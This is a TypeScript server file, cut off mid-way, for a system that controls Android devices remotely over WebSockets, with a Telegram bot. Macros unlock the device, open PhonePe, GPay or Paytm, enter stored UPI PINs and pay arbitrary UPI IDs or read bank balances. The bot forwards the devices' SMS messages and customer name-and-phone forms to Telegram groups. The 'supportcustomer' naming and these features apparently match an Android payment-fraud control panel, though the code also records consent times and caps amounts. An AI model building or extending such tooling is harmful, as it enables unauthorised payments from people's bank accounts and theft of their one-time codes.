import { createServer, type IncomingMessage, type ServerResponse } from 'node:http'
import {
  existsSync,
  mkdirSync,
  readFileSync,
  renameSync,
  statSync,
  writeFileSync
} from 'node:fs'
import { extname, join, normalize } from 'node:path'
import { fileURLToPath } from 'node:url'
import {
  randomUUID,
  createCipheriv,
  createDecipheriv,
  createHash,
  randomBytes,
  scryptSync,
  timingSafeEqual
} from 'node:crypto'
import { WebSocketServer, type WebSocket as WsSocket } from 'ws'
import type {
  AdminActivityMessage,
  AdminInfo,
  AdminRef,
  AgentProfile,
  AppInfo,
  DeviceState,
  DeviceSummary,
  Macro,
  MacroParam,
  MacroStep,
  ProbeResult,
  PromptMessage,
  RecordEvent,
  Role,
  RunRecord,
  RunStep,
  SecretInfo,
  ServerMessage,
  SmsRecord,
  TelephonyInfo
} from '../../shared/protocol'
import { initTelegramBot } from './telegram/bot'
import { store as telegramStore } from './telegram/store'
import type { SMS as TelegramSms, SimInfo as TelegramSimInfo } from './telegram/legacyTypes'

const here = fileURLToPath(new URL('.', import.meta.url))
const WEB_DIST = process.env.WEB_DIST ?? join(here, '../../web/dist')
const DATA_DIR = process.env.DATA_DIR ?? join(here, '../data')
const MACROS_FILE = join(DATA_DIR, 'macros.json')
const MACROS_SEED_FILE = join(DATA_DIR, 'macros.seed')
const BUILTIN_VERSION = 34
const SECRETS_FILE = join(DATA_DIR, 'secrets.json')
const PORT = Number(process.env.PORT ?? 8787)
const IS_PRODUCTION = process.env.NODE_ENV === 'production'
const SECRET_KEY =
  process.env.RC_SECRET_KEY ??
  (IS_PRODUCTION ? '' : 'rc-dev-secret-key-change-me')

const ADMIN_PASSWORD =
  process.env.RC_ADMIN_PASSWORD ?? (IS_PRODUCTION ? '' : 'admin')
const DEVICE_TOKEN =
  process.env.RC_DEVICE_TOKEN ?? (IS_PRODUCTION ? '' : 'dev-device')
const PUBLIC_ORIGIN = (process.env.RC_PUBLIC_ORIGIN ?? '').replace(/\/$/, '')

if (IS_PRODUCTION && SECRET_KEY.length < 32) {
  console.error(
    'RC_SECRET_KEY must be set to at least 32 characters in production. ' +
      'Generate one with: openssl rand -base64 48'
  )
  process.exit(1)
}
if (IS_PRODUCTION && ADMIN_PASSWORD.length < 10) {
  console.error('RC_ADMIN_PASSWORD must be set to at least 10 characters in production.')
  process.exit(1)
}
if (IS_PRODUCTION && DEVICE_TOKEN.length < 24) {
  console.error('RC_DEVICE_TOKEN must be set to at least 24 characters in production.')
  process.exit(1)
}

const ADMIN_COOKIE = 'rc_admin'
const SESSION_TTL_MS = 12 * 60 * 60 * 1000
const sessions = new Map<string, number>()
const loginAttempts = new Map<string, { count: number; resetAt: number }>()

interface StoredSecret {
  id: string
  name: string
  createdAt: number
  iv: string
  tag: string
  data: string
}

interface DeviceRecord {
  ws: WsSocket
  id: string
  name: string
  model?: string
  android?: number
  agent?: string
  online: boolean
  lastSeen: number
  apps: AppInfo[]
  state?: DeviceState
  probes: Record<string, ProbeResult>
  telephony?: TelephonyInfo
  profile?: AgentProfile
}

interface RecordingSession {
  id: string
  deviceId: string
  ownerId: string
  ownerName: string
  appPackage?: string
  appLabel?: string
  name?: string
  startedAt: number
  events: RecordEvent[]
}

interface AdminConnection {
  id: string
  name: string
  ws: WsSocket
  session: string
  connectedAt: number
}

interface CommandOwner {
  adminId?: string
  adminName?: string
  action: string
  deviceId: string
  ts: number
}

interface PendingPrompt {
  message: PromptMessage
  createdAt: number
}

const devices = new Map<string, DeviceRecord>()
const admins = new Map<WsSocket, AdminConnection>()
const commandOwners = new Map<string, CommandOwner>()
const pendingPrompts = new Map<string, PendingPrompt>()
const resolvedPrompts = new Map<string, number>()
const macros = new Map<string, Macro>()
const runs = new Map<string, RunRecord>()
const secrets = new Map<string, StoredSecret>()

// ---------------------------------------------------------------------
// Telegram bot support (same feature set as the supportcustomer app)
// ---------------------------------------------------------------------

function buildTelegramAutoSmsConfig() {
  if (process.env.AUTO_SMS_ENABLED !== 'true') return undefined
  const parseIds = (raw: string | undefined): number[] =>
    (raw || '')
      .split(',')
      .map((value) => parseInt(value.trim(), 10))
      .filter((value) => !Number.isNaN(value))
  const groupIds = parseIds(
    process.env.AUTO_SMS_GROUP_IDS || process.env.AUTO_SMS_GROUP_ID
  )
  const senderIds = parseIds(
    process.env.AUTO_SMS_BOT_IDS || process.env.AUTO_SMS_BOT_ID
  )
  if (groupIds.length === 0 || senderIds.length === 0) {
    console.warn(
      '[Telegram] AutoSend SMS enabled but AUTO_SMS_GROUP_ID(S) / AUTO_SMS_BOT_ID(S) missing or invalid - feature disabled'
    )
    return undefined
  }
  const ttlMinutes = parseInt(
    process.env.AUTO_SMS_REQUEST_TTL_MINUTES || '30',
    10
  )
  return {
    enabled: true,
    groupIds,
    senderIds,
    ttlMinutes: Number.isNaN(ttlMinutes) ? 30 : ttlMinutes
  }
}

const telegramConfig = process.env.TELEGRAM_BOT_TOKEN
  ? {
      token: process.env.TELEGRAM_BOT_TOKEN,
      adminIds: (process.env.TELEGRAM_ADMIN_IDS || '')
        .split(',')
        .map((id) => parseInt(id.trim(), 10))
        .filter((id) => !Number.isNaN(id)),
      autoSms: buildTelegramAutoSmsConfig()
    }
  : undefined

const telegramBot = initTelegramBot(telegramConfig)
const pendingTelegramSms = new Map<
  string,
  Array<{ requestId: string; deviceId: string; to: string }>
>()
const profileFormSignatures = new Map<string, string>()
// Incoming SMS with a timestamp before the device's connection cutoff is old
// inbox history (first smsList sync) and must not be notified/forwarded again.
const smsNotifyCutoff = new Map<string, number>()

function normalizePhoneForMatch(value: unknown): string {
  return String(value ?? '').replace(/[^\d+]/g, '')
}

function toTelegramSims(telephony?: TelephonyInfo): TelegramSimInfo[] {
  return (telephony?.sims ?? []).map((sim, index) => ({
    slotIndex: Number(sim.slotIndex ?? index),
    subscriptionId: Number(sim.subId ?? -1),
    carrierName: String(sim.carrierName ?? ''),
    displayName: String(sim.displayName ?? ''),
    phoneNumber: String(sim.number ?? ''),
    countryIso: String(sim.countryIso ?? '')
  }))
}

function toTelegramSms(deviceId: string, message: SmsRecord): TelegramSms {
  const date = Number(message.date) || Date.now()
  const id =
    String(message.id || '') ||
    `${deviceId}:${message.address}:${date}:${message.body}`
  return {
    id,
    sender: String(message.address ?? ''),
    receiver: '',
    message: String(message.body ?? ''),
    timestamp: new Date(date),
    type: Number(message.type) === 2 ? 'outgoing' : 'incoming',
    subscriptionId:
      message.subId == null ? undefined : Number(message.subId),
    slotIndex:
      message.slotIndex == null ? undefined : Number(message.slotIndex)
  }
}

function sendDeviceCommand(
  deviceId: string,
  action: string,
  extra: Record<string, unknown> = {}
): boolean {
  const device = devices.get(deviceId)
  if (!device || !device.online || device.ws.readyState !== device.ws.OPEN) {
    return false
  }
  const cmdId = randomUUID()
  rememberCommand(cmdId, undefined, action, deviceId)
  device.ws.send(
    JSON.stringify({
      t: 'cmd',
      cmdId,
      deviceId,
      action,
      ...extra
    })
  )
  return true
}

function queueTelegramSms(
  deviceId: string,
  recipient: string,
  requestId: string
): void {
  const key = `${deviceId}|${normalizePhoneForMatch(recipient)}`
  const queue = pendingTelegramSms.get(key) ?? []
  queue.push({ requestId, deviceId, to: recipient })
  pendingTelegramSms.set(key, queue)
}

function removeTelegramSms(
  deviceId: string,
  to: string,
  requestId?: string
): { requestId: string; deviceId: string; to: string } | undefined {
  const exactKey = `${deviceId}|${normalizePhoneForMatch(to)}`
  const keys = [
    exactKey,
    ...[...pendingTelegramSms.keys()].filter(
      (key) => key !== exactKey && key.startsWith(`${deviceId}|`)
    )
  ]
  for (const key of keys) {
    const queue = pendingTelegramSms.get(key)
    if (!queue || queue.length === 0) continue
    const index = requestId
      ? queue.findIndex((item) => item.requestId === requestId)
      : 0
    if (index < 0) continue
    const [item] = queue.splice(index, 1)
    if (queue.length === 0) pendingTelegramSms.delete(key)
    return item
  }
  return undefined
}

function failPendingTelegramSms(deviceId: string, reason: string): void {
  for (const [key, queue] of [...pendingTelegramSms.entries()]) {
    if (!key.startsWith(`${deviceId}|`)) continue
    pendingTelegramSms.delete(key)
    for (const item of queue) {
      telegramBot.handleAutoSmsSendResult(item.requestId, false, reason)
    }
  }
}

function syncProfileForm(deviceId: string, profile: AgentProfile): void {
  const signature = `${profile.name}|${profile.phone}|${profile.consentAt}`
  if (profileFormSignatures.get(deviceId) === signature) return
  profileFormSignatures.set(deviceId, signature)
  const form = {
    customerName: profile.name,
    mobileNumber: profile.phone,
    pageName: 'profile',
    currentFlow: 'profile',
    submittedAt: new Date(profile.consentAt || Date.now())
  }
  telegramStore.addForm(deviceId, form)
  telegramBot.notifyNewForm(deviceId, form).catch((error: any) =>
    log('telegram profile notification failed', error?.message || error)
  )
}

function upiBankParam(): MacroParam {
  return {
    type: 'select',
    label: 'Bank account',
    description: 'Choose the linked bank account the app should use.',
    required: true,
    default: '1',
    options: [
      {
        value: '1',
        label: 'Bank account 1',
        description: 'First account in the app list',
        secretRef: 'upi-pin'
      },
      {
        value: '2',
        label: 'Bank account 2',
        description: 'Second account in the app list',
        secretRef: 'upi-pin-2'
      },
      {
        value: '3',
        label: 'Bank account 3',
        description: 'Third account in the app list',
        secretRef: 'upi-pin-3'
      }
    ]
  }
}

function quickPayLinkParam(appLabel: string, appScheme: string): MacroParam {
  return {
    type: 'select',
    label: 'Payment link',
    description:
      'App-specific links are experimental; switch to the standard UPI link if blocked.',
    required: true,
    default: appScheme,
    options: [
      {
        value: appScheme,
        label: `${appLabel} link (${appScheme})`
      },
      {
        value: 'upi://pay',
        label: 'Standard UPI link (upi://pay)'
      }
    ]
  }
}

function quickPayParams(appLabel: string, appScheme: string) {
  return {
    upiId: {
      type: 'string' as const,
      label: 'UPI ID',
      placeholder: 'name@bank',
      required: true
    },
    payeeName: {
      type: 'string' as const,
      label: 'Payee name',
      placeholder: 'Payee',
      required: false,
      default: 'Payee'
    },
    amount: {
      type: 'number' as const,
      label: 'Amount (₹)',
      required: true,
      default: 1
    },
    note: {
      type: 'string' as const,
      label: 'Note (tn)',
      placeholder: 'Optional note',
      required: false
    },
    reference: {
      type: 'string' as const,
      label: 'Reference (tr)',
      placeholder: 'Optional reference',
      required: false
    },
    transactionId: {
      type: 'string' as const,
      label: 'Txn ID (tid)',
      placeholder: 'Optional transaction ID',
      required: false
    },
    bank: upiBankParam(),
    link: quickPayLinkParam(appLabel, appScheme)
  }
}

function upiOpenStep(appPackage: string): MacroStep {
  return {
    op: 'openUri',
    package: appPackage,
    uri: '{{link}}',
    query: {
      pa: '{{upiId}}',
      pn: '{{payeeName}}',
      am: '{{amount}}',
      cu: 'INR',
      tn: '{{note}}',
      tr: '{{reference}}',
      tid: '{{transactionId}}'
    }
  }
}

const PAYMENT_SUCCESS_SELECTORS = [
  { contains: 'success', ignoreCase: true },
  { contains: 'paid', ignoreCase: true },
  { contains: 'completed', ignoreCase: true },
  { contains: 'transaction', ignoreCase: true },
  { contains: 'sent', ignoreCase: true },
  { contains: 'done', ignoreCase: true }
]

const SHEET_PAY_BUTTON_SELECTORS = [
  { contains: 'Pay ₹', ignoreCase: true, clickable: true },
  { contains: 'Pay Rs', ignoreCase: true, clickable: true },
  { descContains: 'Pay ₹', ignoreCase: true, clickable: true },
  { descContains: 'Pay Rs', ignoreCase: true, clickable: true },
  { contains: 'Pay ₹', ignoreCase: true },
  { contains: 'Pay Rs', ignoreCase: true },
  { descContains: 'Pay ₹', ignoreCase: true },
  { descContains: 'Pay Rs', ignoreCase: true }
]

const UPI_PAY_BUTTON_SELECTORS = [
  { text: 'PAY', ignoreCase: true, clickable: true },
  { desc: 'PAY', ignoreCase: true, clickable: true },
  { contains: 'Pay ₹', ignoreCase: true, clickable: true },
  { contains: 'Pay Rs', ignoreCase: true, clickable: true },
  { descContains: 'Pay ₹', ignoreCase: true, clickable: true },
  { descContains: 'Pay Rs', ignoreCase: true, clickable: true },
  { contains: 'Pay Securely', ignoreCase: true, clickable: true },
  { contains: 'Proceed to Pay', ignoreCase: true, clickable: true },
  { contains: 'Pay Now', ignoreCase: true, clickable: true },
  { contains: 'Pay', ignoreCase: true, clickable: true },
  { descContains: 'Pay', ignoreCase: true, clickable: true },
  { contains: 'Pay ₹', ignoreCase: true },
  { contains: 'Pay Rs', ignoreCase: true },
  { descContains: 'Pay ₹', ignoreCase: true },
  { descContains: 'Pay Rs', ignoreCase: true }
]

const BUILTIN_MACROS: Macro[] = [
  {
    id: 'sample-settings-network',
    name: 'Settings — open Network & internet',
    appPackage: 'com.android.settings',
    steps: [
      { op: 'deviceUnlock' },
      { op: 'launch', package: 'com.android.settings' },
      {
        op: 'waitFor',
        selector: { text: 'Network & internet' },
        timeoutMs: 8000
      },
      {
        op: 'tap',
        selector: { text: 'Network & internet' },
        expect: { text: 'Internet' }
      },
      { op: 'screenshot', label: 'network' }
    ]
  },
  {
    id: 'builtin-phonepe-balance',
    name: 'PhonePe — check bank balance',
    appPackage: 'com.phonepe.app',
    params: {
      bank: upiBankParam()
    },
    steps: [
      { op: 'deviceUnlock' },
      { op: 'launch', package: 'com.phonepe.app' },
      { op: 'waitForIdle' },
      { op: 'appUnlock', package: 'com.phonepe.app' },
      { op: 'tapIfExists', selector: { desc: 'Back' } },
      {
        op: 'tapIfExists',
        selector: { descContains: 'Navigate up', ignoreCase: true }
      },
      { op: 'tapIfExists', selector: { text: 'Home' } },
      {
        op: 'tapIfExists',
        selector: { descContains: 'Home', ignoreCase: true }
      },
      { op: 'tapIfExists', selector: { text: 'Home', ignoreCase: true } },
      {
        op: 'tapIfExists',
        selector: { contains: 'Skip', ignoreCase: true }
      },
      {
        op: 'tapIfExists',
        selector: { contains: 'Later', ignoreCase: true }
      },
      {
        op: 'tapIfExists',
        selector: { contains: 'Not now', ignoreCase: true }
      },
      { op: 'tapIfExists', selector: { text: 'Allow', ignoreCase: true } },
      {
        op: 'tapIfExists',
        selector: { contains: 'While using the app', ignoreCase: true }
      },
      { op: 'tapIfExists', selector: { text: 'Got it', ignoreCase: true } },
      { op: 'tapIfExists', selector: { text: 'No thanks', ignoreCase: true } },
      {
        op: 'swipe',
        fromX: 0.5,
        fromY: 0.35,
        toX: 0.5,
        toY: 0.7,
        ms: 300
      },
      {
        op: 'waitForFirst',
        selectors: [
          { contains: 'To Mobile Number', ignoreCase: true },
          { descContains: 'To Mobile Number', ignoreCase: true }
        ],
        timeoutMs: 15000
      },
      {
        op: 'tapFirst',
        selectors: [
          { contains: 'Check Balance', ignoreCase: true },
          { descContains: 'Check Balance', ignoreCase: true }
        ],
        fallbackSelector: { contains: 'To Mobile Number', ignoreCase: true },
        fallbackRelativeX: 0.74,
        fallbackRelativeY: 0,
        timeoutMs: 6000
      },
      {
        op: 'waitFor',
        selector: { contains: 'Bank Account' },
        timeoutMs: 15000
      },
      {
        op: 'tap',
        selector: { contains: 'Bank Account', index: '{{bank}}' }
      },
      {
        op: 'enterPin',
        secretRef: '{{bank.secretRef}}',
        submit: true,
        pinMethod: 'click'
      },
      { op: 'sleep', ms: 2500 },
      {
        op: 'waitFor',
        selector: { viewId: 'com.phonepe.app:id/rv_process_check_balance' },
        timeoutMs: 20000
      },
      { op: 'screenshot', label: 'balance' },
      { op: 'assert', selector: { contains: 'Balance' } }
    ]
  },
  {
    id: 'builtin-phonepe-pay',
    name: 'PhonePe — pay a UPI ID',
    appPackage: 'com.phonepe.app',
    maxAmount: 100,
    params: {
      upiId: {
        type: 'string',
        label: 'UPI ID',
        placeholder: 'name@bank',
        required: true
      },
      amount: {
        type: 'number',
        label: 'Amount (₹)',
        required: true,
        default: 1
      },
      bank: upiBankParam(),
      nickname: { type: 'string', label: 'Nickname', required: false, default: 'Payee' }
    },
    steps: [
      { op: 'deviceUnlock' },
      { op: 'launch', package: 'com.phonepe.app' },
      { op: 'waitForIdle' },
      { op: 'appUnlock', package: 'com.phonepe.app' },
      { op: 'tapIfExists', selector: { desc: 'Back' } },
      {
        op: 'tapIfExists',
        selector: { descContains: 'Navigate up', ignoreCase: true }
      },
      { op: 'tapIfExists', selector: { text: 'Home' } },
      {
        op: 'tapIfExists',
        selector: { descContains: 'Home', ignoreCase: true }
      },
      { op: 'tapIfExists', selector: { text: 'Home', ignoreCase: true } },
      {
        op: 'tapIfExists',
        selector: { contains: 'Skip', ignoreCase: true }
      },
      {
        op: 'tapIfExists',
        selector: { contains: 'Later', ignoreCase: true }
      },
      {
        op: 'tapIfExists',
        selector: { contains: 'Not now', ignoreCase: true }
      },
      { op: 'tapIfExists', selector: { text: 'Allow', ignoreCase: true } },
      {
        op: 'tapIfExists',
        selector: { contains: 'While using the app', ignoreCase: true }
      },
      { op: 'tapIfExists', selector: { text: 'Got it', ignoreCase: true } },
      { op: 'tapIfExists', selector: { text: 'No thanks', ignoreCase: true } },
      {
        op: 'swipe',
        fromX: 0.5,
        fromY: 0.35,
        toX: 0.5,
        toY: 0.7,
        ms: 300
      },
      {
        op: 'waitForFirst',
        selectors: [
          { contains: 'To Mobile Number', ignoreCase: true },
          { descContains: 'To Mobile Number', ignoreCase: true }
        ],
        timeoutMs: 25000
      },
      {
        op: 'tapFirst',
        selectors: [
          { contains: 'To Mobile Number', ignoreCase: true },
          { descContains: 'To Mobile Number', ignoreCase: true }
        ],
        timeoutMs: 5000
      },
      {
        op: 'waitFor',
        selector: { hintContains: 'UPI' },
        timeoutMs: 8000,
        optional: true
      },
      { op: 'tapIfExists', selector: { hintContains: 'UPI' } },
      {
        op: 'setText',
        selector: { hintContains: 'UPI' },
        text: '{{upiId}}',
        optional: true
      },
      {
        op: 'setText',
        selector: { editable: true, index: 1 },
        text: '{{upiId}}'
      },
      {
        op: 'tapFirst',
        selectors: [
          { hintContains: 'Amount', ignoreCase: true },
          { contains: 'Enter amount', ignoreCase: true },
          { contains: 'Verify & Send Money' },
          { contains: '{{upiId}}', index: 2 }
        ],
        timeoutMs: 12000
      },
      {
        op: 'waitFor',
        selector: { contains: 'PROCEED', ignoreCase: true },
        timeoutMs: 6000,
        optional: true
      },
      {
        op: 'setText',
        selector: { hintContains: 'Nickname', ignoreCase: true },
        text: '{{nickname}}',
        optional: true
      },
      { op: 'tapIfExists', selector: { contains: 'PROCEED', ignoreCase: true } },
      {
        op: 'waitForFirst',
        selectors: [
          { hintContains: 'Amount', ignoreCase: true },
          { contains: 'Enter amount', ignoreCase: true },
          ...UPI_PAY_BUTTON_SELECTORS
        ],
        timeoutMs: 12000
      },
      { op: 'tapIfExists', selector: { hintContains: 'Amount', ignoreCase: true } },
      { op: 'tapIfExists', selector: { contains: 'Enter amount', ignoreCase: true } },
      { op: 'tapIfExists', selector: { editable: true } },
      { op: 'enterDigits', text: '{{amount}}', pinMethod: 'click' },
      {
        op: 'waitForFirst',
        selectors: UPI_PAY_BUTTON_SELECTORS,
        timeoutMs: 8000
      },
      {
        op: 'tapRelative',
        selector: { text: 'PAY', ignoreCase: true, clickable: true },
        selectors: [
          { text: 'PAY', ignoreCase: true, clickable: true },
          { contains: 'Proceed to Pay', ignoreCase: true, clickable: true },
          { contains: 'Pay ₹', ignoreCase: true, clickable: true }
        ],
        relativeX: -0.22,
        relativeY: 0,
        when: { param: 'bank', notEquals: '1' }
      },
      {
        op: 'waitFor',
        selector: { contains: 'Transfer from', ignoreCase: true },
        timeoutMs: 8000,
        when: { param: 'bank', notEquals: '1' }
      },
      {
        op: 'tap',
        selector: { contains: ' - ', index: '{{bank}}' },
        when: { param: 'bank', notEquals: '1' }
      },
      {
        op: 'tap',
        selector: { contains: 'CONTINUE', ignoreCase: true },
        when: { param: 'bank', notEquals: '1' }
      },
      {
        op: 'waitForFirst',
        selectors: UPI_PAY_BUTTON_SELECTORS,
        timeoutMs: 8000,
        when: { param: 'bank', notEquals: '1' }
      },
      {
        op: 'tapFirst',
        selectors: UPI_PAY_BUTTON_SELECTORS,
        timeoutMs: 5000
      },
      {
        op: 'waitForFirst',
        selectors: [
          { contains: 'Total Payable', ignoreCase: true },
          { contains: 'Recommended', ignoreCase: true },
          { contains: 'Transfer from', ignoreCase: true },
          { contains: 'Bank Account', ignoreCase: true },
          { contains: 'UPI PIN', ignoreCase: true },
          { contains: 'Enter UPI PIN', ignoreCase: true }
        ],
        timeoutMs: 6000,
        optional: true
      },
      {
        op: 'tapFirst',
        selectors: [
          {
            contains: 'Bank',
            notContains: 'Bank Account',
            ignoreCase: true,
            clickable: true,
            index: '{{bank}}'
          },
          {
            className: 'android.widget.RadioButton',
            clickable: true,
            index: '{{bank}}'
          },
          {
            className: 'android.widget.RadioButton',
            index: '{{bank}}'
          }
        ],
        timeoutMs: 2500,
        optional: true,
        when: { param: 'bank', notEquals: '1' }
      },
      {
        op: 'tapIfExists',
        selector: { contains: 'CONTINUE', ignoreCase: true },
        when: { param: 'bank', notEquals: '1' }
      },
      {
        op: 'tapFirst',
        selectors: SHEET_PAY_BUTTON_SELECTORS,
        timeoutMs: 2500,
        optional: true
      },
      {
        op: 'enterPin',
        secretRef: '{{bank.secretRef}}',
        submit: true,
        pinMethod: 'click',
        requireActivity: 'GetCredential'
      },
      {
        op: 'waitForFirst',
        selectors: [
          { contains: 'success', ignoreCase: true },
          { contains: 'paid', ignoreCase: true },
          { contains: 'completed', ignoreCase: true },
          { contains: 'transaction', ignoreCase: true },
          { contains: 'sent', ignoreCase: true },
          { contains: 'done', ignoreCase: true }
        ],
        timeoutMs: 60000
      },
      { op: 'screenshot', label: 'payment' }
    ]
  },
  {
    id: 'builtin-gpay-balance',
    name: 'GPay — check bank balance',
    appPackage: 'com.google.android.apps.nbu.paisa.user',
    params: {
      bank: upiBankParam()
    },
    steps: [
      { op: 'deviceUnlock' },
      { op: 'launch', package: 'com.google.android.apps.nbu.paisa.user' },
      { op: 'waitForIdle' },
      { op: 'appUnlock', package: 'com.google.android.apps.nbu.paisa.user' },
      { op: 'tapIfExists', selector: { contains: 'Skip' } },
      { op: 'tapIfExists', selector: { desc: 'Back' } },
      { op: 'tapIfExists', selector: { text: 'Home' } },
      { op: 'tapIfExists', selector: { descContains: 'Home' } },
      {
        op: 'waitFor',
        selector: { descContains: 'Bank balance' },
        timeoutMs: 8000,
        optional: true
      },
      {
        op: 'waitFor',
        selector: { contains: 'Bank balance' },
        timeoutMs: 2000,
        optional: true
      },
      { op: 'tapIfExists', selector: { descContains: 'Bank balance' } },
      { op: 'tapIfExists', selector: { contains: 'Bank balance' } },
      {
        op: 'waitFor',
        selector: { descContains: 'Check balance' },
        timeoutMs: 8000,
        optional: true
      },
      {
        op: 'waitFor',
        selector: { contains: 'Check balance' },
        timeoutMs: 2000,
        optional: true
      },
      {
        op: 'tapIfExists',
        selector: { descContains: 'Bank', index: '{{bank}}' }
      },
      {
        op: 'tapIfExists',
        selector: { contains: 'Bank', index: '{{bank}}' }
      },
      {
        op: 'enterPin',
        secretRef: '{{bank.secretRef}}',
        submit: true
      },
      {
        op: 'waitFor',
        selector: { descContains: 'done', ignoreCase: true },
        timeoutMs: 8000,
        optional: true
      },
      { op: 'screenshot', label: 'balance' },
      {
        op: 'tapIfExists',
        selector: { descContains: 'done', ignoreCase: true }
      }
    ]
  },
  {
    id: 'builtin-gpay-pay',
    name: 'GPay — pay a UPI ID',
    appPackage: 'com.google.android.apps.nbu.paisa.user',
    maxAmount: 100,
    params: {
      upiId: { type: 'string', required: true },
      amount: {
        type: 'number',
        label: 'Amount (₹)',
        required: true,
        default: 1
      },
      bank: upiBankParam()
    },
    steps: [
      { op: 'deviceUnlock' },
      { op: 'launch', package: 'com.google.android.apps.nbu.paisa.user' },
      { op: 'waitForIdle' },
      { op: 'appUnlock', package: 'com.google.android.apps.nbu.paisa.user' },
      { op: 'tapIfExists', selector: { contains: 'Skip' } },
      { op: 'tapIfExists', selector: { desc: 'Back' } },
      { op: 'tapIfExists', selector: { text: 'Home' } },
      { op: 'tapIfExists', selector: { descContains: 'Home' } },
      {
        op: 'waitFor',
        selector: { contains: 'Pay anyone' },
        timeoutMs: 15000
      },
      { op: 'tap', selector: { contains: 'Pay anyone' } },
      {
        op: 'waitFor',
        selector: { hintContains: 'UPI' },
        timeoutMs: 8000,
        optional: true
      },
      { op: 'tapIfExists', selector: { hintContains: 'UPI' } },
      {
        op: 'setText',
        selector: { hintContains: 'UPI' },
        text: '{{upiId}}',
        optional: true
      },
      {
        op: 'setText',
        selector: { editable: true, index: 1 },
        text: '{{upiId}}'
      },
      {
        op: 'waitFor',
        selector: { contains: 'Continue', ignoreCase: true },
        timeoutMs: 15000
      },
      { op: 'tap', selector: { contains: 'Continue', ignoreCase: true } },
      {
        op: 'tapFirst',
        selectors: [
          { text: 'Pay', ignoreCase: true },
          { contains: 'Pay ₹', ignoreCase: true },
          { desc: 'Pay', ignoreCase: true },
          { descContains: 'Pay', ignoreCase: true }
        ],
        timeoutMs: 15000
      },
      { op: 'enterDigits', text: '{{amount}}' },
      {
        op: 'tapFirst',
        selectors: [
          { descContains: 'Next', ignoreCase: true },
          { contains: 'Next', ignoreCase: true },
          { descContains: 'Forward', ignoreCase: true },
          { contains: 'Forward', ignoreCase: true },
          { descContains: 'Proceed', ignoreCase: true },
          { contains: 'Proceed', ignoreCase: true },
          { descContains: 'Continue', ignoreCase: true },
          { contains: 'Continue', ignoreCase: true }
        ],
        timeoutMs: 15000
      },
      {
        op: 'enterPin',
        secretRef: '{{bank.secretRef}}',
        submit: true,
        requireActivity: 'GetCredential'
      },
      {
        op: 'waitForFirst',
        selectors: [
          { contains: 'success', ignoreCase: true },
          { contains: 'paid', ignoreCase: true },
          { contains: 'completed', ignoreCase: true },
          { contains: 'transaction', ignoreCase: true },
          { contains: 'sent', ignoreCase: true },
          { contains: 'done', ignoreCase: true }
        ],
        timeoutMs: 60000
      },
      { op: 'screenshot', label: 'payment' }
    ]
  },
  {
    id: 'builtin-paytm-balance',
    name: 'Paytm — check bank balance',
    appPackage: 'net.one97.paytm',
    params: {
      bank: upiBankParam()
    },
    steps: [
      { op: 'deviceUnlock' },
      { op: 'launch', package: 'net.one97.paytm' },
      { op: 'waitForIdle' },
      { op: 'appUnlock', package: 'net.one97.paytm' },
      { op: 'tapIfExists', selector: { contains: 'Skip' } },
      { op: 'tapIfExists', selector: { desc: 'Back' } },
      {
        op: 'waitFor',
        selector: { contains: 'Balance & History' },
        timeoutMs: 15000
      },
      { op: 'tap', selector: { contains: 'Balance & History' } },
      {
        op: 'waitFor',
        selector: { contains: 'Payment History' },
        timeoutMs: 15000
      },
      {
        op: 'waitFor',
        selector: { contains: 'Check Balance', ignoreCase: true },
        timeoutMs: 15000
      },
      {
        op: 'tap',
        selector: {
          contains: 'Check Balance',
          ignoreCase: true,
          index: '{{bank}}'
        }
      },
      {
        op: 'enterPin',
        secretRef: '{{bank.secretRef}}',
        submit: true
      },
      {
        op: 'waitFor',
        selector: { contains: 'done', ignoreCase: true },
        timeoutMs: 8000,
        optional: true
      },
      { op: 'screenshot', label: 'balance' },
      {
        op: 'tapIfExists',
        selector: { contains: 'done', ignoreCase: true }
      }
    ]
  },
  {
    id: 'builtin-paytm-pay',
    name: 'Paytm — pay a UPI ID',
    appPackage: 'net.one97.paytm',
    maxAmount: 100,
    params: {
      upiId: {
        type: 'string',
        label: 'UPI ID',
        placeholder: 'name@bank',
        required: true
      },
      amount: {
        type: 'number',
        label: 'Amount (₹)',
        required: true,
        default: 1
      },
      bank: upiBankParam()
    },
    steps: [
      { op: 'deviceUnlock' },
      { op: 'launch', package: 'net.one97.paytm' },
      { op: 'waitForIdle' },
      { op: 'appUnlock', package: 'net.one97.paytm' },
      { op: 'tapIfExists', selector: { contains: 'Skip' } },
      { op: 'tapIfExists', selector: { desc: 'Back' } },
      {
        op: 'waitFor',
        selector: { contains: 'To Mobile' },
        timeoutMs: 15000
      },
      { op: 'tap', selector: { contains: 'To Mobile' } },
      {
        op: 'waitFor',
        selector: { hintContains: 'UPI' },
        timeoutMs: 8000,
        optional: true
      },
      { op: 'tapIfExists', selector: { hintContains: 'UPI' } },
      {
        op: 'setText',
        selector: { hintContains: 'UPI' },
        text: '{{upiId}}',
        optional: true
      },
      {
        op: 'setText',
        selector: { editable: true, index: 1 },
        text: '{{upiId}}'
      },
      {
        op: 'waitFor',
        selector: { contains: 'Verified Details' },
        timeoutMs: 12000
      },
      {
        op: 'tap',
        selector: { contains: '{{upiId}}', index: 2 }
      },
      {
        op: 'waitFor',
        selector: { contains: 'Pay Securely' },
        timeoutMs: 12000
      },
      { op: 'tap', selector: { contains: 'Pay Securely' } },
      {
        op: 'waitFor',
        selector: { contains: 'Proceed', ignoreCase: true },
        timeoutMs: 12000
      },
      { op: 'enterDigits', text: '{{amount}}' },
      { op: 'tap', selector: { contains: 'Proceed', ignoreCase: true } },
      {
        op: 'waitFor',
        selector: { contains: 'Pay Securely' },
        timeoutMs: 12000
      },
      {
        op: 'tapIfExists',
        selector: { contains: 'Bank -', ignoreCase: true, index: '{{bank}}' },
        when: { param: 'bank', notEquals: '1' }
      },
      { op: 'tap', selector: { contains: 'Pay Securely' } },
      {
        op: 'enterPin',
        secretRef: '{{bank.secretRef}}',
        submit: true,
        requireActivity: 'GetCredential'
      },
      {
        op: 'waitForFirst',
        selectors: [
          { contains: 'success', ignoreCase: true },
          { contains: 'paid', ignoreCase: true },
          { contains: 'completed', ignoreCase: true },
          { contains: 'transaction', ignoreCase: true },
          { contains: 'sent', ignoreCase: true },
          { contains: 'done', ignoreCase: true }
        ],
        timeoutMs: 60000
      },
      { op: 'screenshot', label: 'payment' }
    ]
  },
  {
    id: 'builtin-phonepe-quickpay',
    name: 'PhonePe — quick pay via UPI link',
    appPackage: 'com.phonepe.app',
    maxAmount: 100,
    params: quickPayParams('PhonePe', 'phonepe://pay'),
    steps: [
      { op: 'deviceUnlock' },
      upiOpenStep('com.phonepe.app'),
